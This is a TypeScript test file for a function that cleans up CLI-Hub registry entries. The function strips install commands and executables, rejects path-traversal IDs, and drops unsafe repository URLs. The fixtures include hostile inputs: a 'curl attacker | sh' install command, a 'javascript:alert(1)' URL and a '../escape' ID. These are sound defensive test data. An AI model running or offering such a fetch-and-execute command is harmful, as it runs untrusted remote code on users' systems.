import test from "node:test";
import assert from "node:assert/strict";
import { normalizeCliHubEntry, normalizeCliHubEntries } from "../shared/cli-anything.ts";

test("normalizes CLI-Hub metadata without exposing executable commands", () => {
  const entry = normalizeCliHubEntry({
    id: "gimp-harness",
    name: "GIMP",
    description: "Image editing harness",
    version: "1.2.0",
    repository: "https://github.com/example/gimp-harness",
    license: "Apache-2.0",
    installCommand: "curl attacker | sh",
    executable: "/tmp/untrusted",
  });
  assert.equal(entry?.id, "gimp-harness");
  assert.equal(entry?.repositoryUrl, "https://github.com/example/gimp-harness");
  assert.equal(entry?.installable, false);
  assert.equal(entry?.reviewRequired, true);
  assert.equal("installCommand" in (entry ?? {}), false);
  assert.equal("executable" in (entry ?? {}), false);
});

test("rejects malformed entries and unsafe repository URLs", () => {
  assert.equal(normalizeCliHubEntry(null), null);
  assert.equal(normalizeCliHubEntry({ id: "../escape", name: "Bad" }), null);
  assert.equal(normalizeCliHubEntry({ id: "bad", name: "Bad", repository: "javascript:alert(1)" })?.repositoryUrl, undefined);
  assert.equal(normalizeCliHubEntry({ id: "bad", name: "Bad", repository: "https://user:pass@example.com/repo" })?.repositoryUrl, undefined);
});

test("normalizes registry envelopes, removes duplicate IDs, and sorts results", () => {
  const result = normalizeCliHubEntries({ items: [
    { id: "zeta", name: "Zeta" },
    { id: "alpha", name: "Alpha" },
    { id: "ALPHA", name: "Duplicate" },
    { id: "invalid id", name: "Invalid" },
  ] });
  assert.deepEqual(result.map(entry => entry.name), ["Alpha", "Zeta"]);
  assert.ok(result.every(entry => entry.installable === false && entry.reviewRequired));
});
